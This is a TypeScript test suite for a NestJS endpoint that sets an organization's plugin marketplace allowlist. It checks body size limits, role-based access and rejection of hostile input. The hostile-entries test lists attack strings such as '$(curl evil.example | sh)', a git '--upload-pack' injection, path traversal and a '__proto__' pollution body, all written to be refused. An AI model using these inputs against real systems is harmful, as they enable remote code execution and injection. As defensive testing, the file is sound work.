import type { AddressInfo } from 'node:net';
import { type CanActivate, type ExecutionContext, type INestApplication } from '@nestjs/common';
import { APP_GUARD } from '@nestjs/core';
import { Test } from '@nestjs/testing';
import { CachedSettingsReader } from '@claw/shared-settings';
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { GlobalExceptionFilter } from '../../../../app/filters/global-exception.filter';
import {
  PLUGIN_MARKETPLACE_LIMITS,
  SERVICE_JSON_BODY_LIMIT_BYTES,
} from '../../constants/plugin-marketplace.constants';
import { OrganizationRole, Prisma } from '../../../../generated/prisma';
import { OrganizationRepository } from '../../repositories/organization.repository';
import { OrganizationAccessService } from '../../services/organization-access.service';
import { OrganizationMembershipService } from '../../services/organization-membership.service';
import { OrganizationPolicyService } from '../../services/organization-policy.service';
import { extensionTransportSchema } from '../../__fixtures__/extension-organization-policy.contract';
import { FleetController } from '../fleet.controller';

const ORG = 'org-http';
const roles: Record<string, OrganizationRole> = {
  'user-owner': OrganizationRole.OWNER,
  'user-admin': OrganizationRole.ADMIN,
  'user-member': OrganizationRole.MEMBER,
};

/** Stands in for the JWT guard: the caller is whoever `x-test-user` names. */
class HeaderUserGuard implements CanActivate {
  canActivate(context: ExecutionContext): boolean {
    const request = context.switchToHttp().getRequest<{
      headers: Record<string, string>;
      user?: { id: string; email: string; role: string };
    }>();
    const id = request.headers['x-test-user'] ?? 'nobody';
    request.user = { id, email: `${id}@claw.local`, role: 'USER' };
    return true;
  }
}

/** Every character as a six-byte `\uXXXX` escape: the worst case rules/11 item 8 plans for. */
const escaped = (text: string): string =>
  [...text]
    .map((character) => `\\u${character.charCodeAt(0).toString(16).padStart(4, '0')}`)
    .join('');

describe('organization plugin marketplace allowlist over HTTP (F081, ADR-235)', () => {
  let app: INestApplication;
  let base = '';
  const stored = new Map<string, Record<string, unknown>>();
  const upsertPolicy = vi.fn((organizationId: string, data: Record<string, unknown>) => {
    const row = {
      ...data,
      allowedPluginMarketplaces:
        data['allowedPluginMarketplaces'] === Prisma.DbNull
          ? null
          : data['allowedPluginMarketplaces'],
      allowedRunnerPlatforms: null,
    };
    stored.set(organizationId, row);
    return Promise.resolve(row);
  });

  beforeAll(async () => {
    const repository = {
      findMembershipForUser: vi.fn((organizationId: string, userId: string) => {
        const role = organizationId === ORG ? roles[userId] : undefined;
        return Promise.resolve(role === undefined ? null : { organizationId, userId, role });
      }),
      findPolicy: vi.fn((organizationId: string) =>
        Promise.resolve(stored.get(organizationId) ?? null),
      ),
      listPoliciesForUser: vi.fn((userId: string) =>
        Promise.resolve(roles[userId] === undefined ? [] : [...stored.values()]),
      ),
      upsertPolicy,
    };
    const moduleRef = await Test.createTestingModule({
      controllers: [FleetController],
      providers: [
        OrganizationPolicyService,
        OrganizationAccessService,
        { provide: OrganizationRepository, useValue: repository },
        { provide: OrganizationMembershipService, useValue: {} },
        { provide: CachedSettingsReader, useValue: { get: () => false } },
        { provide: APP_GUARD, useClass: HeaderUserGuard },
      ],
    }).compile();
    app = moduleRef.createNestApplication({ logger: false });
    app.useGlobalFilters(new GlobalExceptionFilter());
    await app.listen(0);
    base = `http://127.0.0.1:${(app.getHttpServer().address() as AddressInfo).port}`;
  });

  afterAll(async () => {
    await app.close();
  });

  beforeEach(() => {
    stored.clear();
    upsertPolicy.mockClear();
  });

  const call = async (
    user: string,
    method: 'GET' | 'PUT',
    path: string,
    rawBody?: string,
  ): Promise<{ status: number; json: Record<string, unknown> }> => {
    const response = await fetch(`${base}/agent/organizations/${path}`, {
      method,
      headers: { 'content-type': 'application/json', 'x-test-user': user },
      ...(rawBody === undefined ? {} : { body: rawBody }),
    });
    const text = await response.text();
    return {
      status: response.status,
      json: text === '' ? {} : (JSON.parse(text) as Record<string, unknown>),
    };
  };

  it('sets, reads and serves the list; the strict extension transport accepts the response', async () => {
    const put = await call(
      'user-admin',
      'PUT',
      `${ORG}/policy`,
      JSON.stringify({
        allowedPluginMarketplaces: [
          'https://plugins.acme.example/',
          'https://plugins.acme.example',
        ],
      }),
    );
    expect(put.status).toBe(200);
    expect(put.json['allowedPluginMarketplaces']).toEqual(['https://plugins.acme.example']);

    const effective = await call('user-member', 'GET', 'policy/effective');
    expect(effective.status).toBe(200);
    expect(extensionTransportSchema.parse(effective.json).allowedPluginMarketplaces).toEqual([
      'https://plugins.acme.example',
    ]);
    expect((await call('user-member', 'GET', `${ORG}/policy`)).json).toMatchObject({
      allowedPluginMarketplaces: ['https://plugins.acme.example'],
    });
  });

  it('accepts a worst-case body (20 entries x 512 characters, all \\uXXXX escapes) below the JSON limit', async () => {
    const prefix = 'https://h.example/';
    const entries = Array.from(
      { length: PLUGIN_MARKETPLACE_LIMITS.entries },
      (_, index) =>
        `${prefix}${String(index).padStart(3, '0')}${'a'.repeat(PLUGIN_MARKETPLACE_LIMITS.entryLength - prefix.length - 3)}`,
    );
    const raw = `{"allowedPluginMarketplaces":[${entries.map((entry) => `"${escaped(entry)}"`).join(',')}]}`;
    expect(Buffer.byteLength(raw)).toBeGreaterThan(60_000);
    expect(Buffer.byteLength(raw)).toBeLessThan(SERVICE_JSON_BODY_LIMIT_BYTES);

    const put = await call('user-owner', 'PUT', `${ORG}/policy`, raw);

    expect(put.status).toBe(200);
    expect(put.json['allowedPluginMarketplaces']).toEqual(entries);
  });

  it('answers 413 above the JSON limit and stores nothing', async () => {
    const raw = JSON.stringify({ allowedPluginMarketplaces: [], padding: 'x'.repeat(110_000) });

    const put = await call('user-owner', 'PUT', `${ORG}/policy`, raw);

    expect(put.status).toBe(413);
    expect(upsertPolicy).not.toHaveBeenCalled();
  });

  it('refuses hostile entries with 400 and the rule code per entry, storing nothing', async () => {
    const hostile = [
      'http://m.example',
      'https://user:pw@m.example',
      'javascript:alert(1)',
      'https://m.example/\u202e',
      '$(curl evil.example | sh)',
      'git+https://github.com/acme/p.git#--upload-pack=x',
      '/opt/../etc',
    ];
    for (const entry of hostile) {
      const put = await call(
        'user-owner',
        'PUT',
        `${ORG}/policy`,
        JSON.stringify({ allowedPluginMarketplaces: [entry] }),
      );
      expect(put.status, entry).toBe(400);
      expect(Object.keys((put.json['errors'] ?? {}) as object)).toEqual([
        'allowedPluginMarketplaces.0',
      ]);
    }
    expect(upsertPolicy).not.toHaveBeenCalled();
  });

  // The pipe runs before the role check, so a plain member (or any signed-in
  // user naming any organization id) reaches it with a body of this size.
  it('answers a huge separator-run entry from a non-administrator with a fast 400', async () => {
    const raw = JSON.stringify({ allowedPluginMarketplaces: [`${'/'.repeat(90_000)}a`] });
    const started = performance.now();

    const put = await call('user-member', 'PUT', `${ORG}/policy`, raw);

    expect(performance.now() - started).toBeLessThan(1_000);
    expect(put.status).toBe(400);
    expect(upsertPolicy).not.toHaveBeenCalled();
  });

  it('refuses mass assignment and a prototype key with 400', async () => {
    for (const raw of [
      '{"allowedPluginMarketplaces":["https://m.example"],"organizationId":"other"}',
      '{"allowedPluginMarketplaces":["https://m.example"],"__proto__":{"polluted":true}}',
    ]) {
      expect((await call('user-owner', 'PUT', `${ORG}/policy`, raw)).status).toBe(400);
    }
    expect(upsertPolicy).not.toHaveBeenCalled();
    expect(({} as Record<string, unknown>)['polluted']).toBeUndefined();
  });

  it('answers 403 to a plain member and 404 to an outsider, and writes nothing', async () => {
    const body = JSON.stringify({ allowedPluginMarketplaces: ['https://m.example'] });

    expect((await call('user-member', 'PUT', `${ORG}/policy`, body)).status).toBe(403);
    expect((await call('user-stranger', 'PUT', `${ORG}/policy`, body)).status).toBe(404);
    expect((await call('user-owner', 'PUT', 'org-unknown/policy', body)).status).toBe(404);
    expect(upsertPolicy).not.toHaveBeenCalled();
  });
});
